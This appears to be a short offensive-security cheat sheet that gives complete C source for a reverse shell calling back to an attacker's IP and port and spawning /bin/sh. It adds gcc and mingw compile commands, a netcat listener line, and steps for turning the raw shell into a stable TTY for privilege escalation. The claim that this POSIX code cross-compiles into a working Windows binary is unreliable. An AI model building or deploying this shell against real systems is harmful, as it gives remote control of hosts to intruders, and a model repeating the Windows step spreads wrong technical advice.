# C Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

For targets with no scripting interpreter but a compiler, or when you want a small binary to drop. Compile locally and transfer it over if the box has no gcc.

## Usage
Copy the block below into a new file, for example `shell.c`, and set your IP and port.

```c
#include <stdio.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>

int main(void) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a;
    a.sin_family = AF_INET;
    a.sin_port = htons(PORT);
    a.sin_addr.s_addr = inet_addr("IP");
    connect(s, (struct sockaddr *)&a, sizeof(a));
    dup2(s, 0); dup2(s, 1); dup2(s, 2);
    execve("/bin/sh", NULL, NULL);
    return 0;
}
```

Compile for Linux.

```bash
gcc shell.c -o shell
```

Cross-compile for Windows from your Kali box.

```bash
x86_64-w64-mingw32-gcc shell.c -o shell.exe
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Run the binary on the target.

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.
